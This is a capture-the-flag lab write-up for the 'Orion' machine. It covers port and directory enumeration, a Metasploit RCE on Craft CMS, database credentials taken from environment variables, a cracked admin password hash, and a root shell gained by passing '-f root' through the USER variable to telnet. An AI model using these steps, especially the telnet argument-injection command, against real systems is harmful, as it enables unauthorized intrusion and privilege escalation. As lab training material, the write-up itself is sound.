# Orion

#### Difficulty: Easy | OS: Linux

## Information Gathering

First thing we do when approaching a new machine is a port scanning with `nmap` to see what services are exposed:

![nmap](images/nmap.png)

From this scan we see that we have only SSH and a Web Server; we go check the server on port 80:

![web1](images/web.png)

It seems like there is just an html page with nothing we can do.

## Web Enumeration

Let's try to enumerate some common directories using ```gobuster```:

```bash
azi@azi:~/htb-labs/machines/Orion$ gobuster dir -u http://orion.htb -w ~/htb-labs/wordlists/wordlists/discovery/common.txt 
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://orion.htb
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /home/azi/htb-labs/wordlists/wordlists/discovery/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================

...

/admin                (Status: 302) [Size: 0] [--> http://orion.htb/admin/login]

```

Let's go to visit the ```/admin/login``` page:

![web2](images/web2.png)

We are presented to a login page; we can see that the service and its version are ```Craft CMS 5.6.16```

## Exploitation

Searching on ```metasploit``` we can see that this version is affected by ```CVE-2025-32432```, which allows a pre-authentication RCE.

![metasploit](images/metasploit.png)

## Information Gathering

Now that we have a shell as ```www-data```, we can start gathering informations; we can find some credentials stored in environment variables:

```bash
CRAFT_DEV_MODE=true
CRAFT_DB_DRIVER=mysql
USER=www-data
HOME=/var/www
OLDPWD=/var/www/html/craft/web
CRAFT_APP_ID=CraftCMS--67912ad2-1f1b-4993-bfec-e64daa5c23ff
CRAFT_ENVIRONMENT=dev
CRAFT_ALLOW_ADMIN_CHANGES=true
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PASSWORD=SuperSecureCraft123Pass!
CRAFT_DB_SCHEMA=
CRAFT_DB_USER=root
CRAFT_DISALLOW_ROBOTS=true
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=orion
CRAFT_DB_TABLE_PREFIX=
PWD=/var/www/html/craft
PRIMARY_SITE_URL=http://orion.htb/
CRAFT_SECURITY_KEY=RRS86F6i2JQKdC6kfEI7frVxA47WVMx8
```

We can see that port ```3306``` is listening:

![ports](images/ports.png)

Using the given credentials we are able to login to the database and gather the following informations:

```sql
users
──────────────────────────────────────────────────────────────────────────────
id                         1
photoId                    NULL
affiliatedSiteId           NULL
active                     1
pending                    0
locked                     0
suspended                  0
admin                      1
username                   admin
fullName                   NULL
firstName                  NULL
lastName                   NULL
email                      adam@orion.htb
password                   $2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS
lastLoginDate              2026-03-12 11:25:04
lastLoginAttemptIp         NULL
invalidLoginWindowStart    NULL
invalidLoginCount          NULL
lastInvalidLoginDate       NULL
lockoutDate                NULL
hasDashboard               1
verificationCode           NULL
verificationCodeIssuedDate NULL
unverifiedEmail            NULL
passwordResetRequired      0
lastPasswordChangeDate     2026-03-12 11:24:51
dateCreated                2026-03-06 11:24:45
dateUpdated                2026-03-12 11:25:04
──────────────────────────────────────────────────────────────────────────────
1 row in set (0.000 sec)
```

## Password Cracking

We can now try to crack the hash we found using ```hashcat```:

```
azi@azi:~/htb-labs/machines/Orion$ hashcat -m 3200 -a 0 hash ~/htb-labs/wordlists/wordlists/famous/rockyou.txt --show

$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS:darkangel
```

We can now ```ssh``` as adam.

## Information Gathering

Now that we are logged in we can see that there is ```telnet``` listening on port 23; let's go check the version:

![port2](images/ports2.png)

Searching on the web we see that the version running on the target is affected to ```CVE-2026-24061```, which allows a privilege escalation due to an authentication skip after setting the ```USER``` environment variable to ```root```

## Privilege Escalation

```bash
adam@orion:~$ USER="-f root" telnet -a 127.0.0.1

root@orion:~# 

```
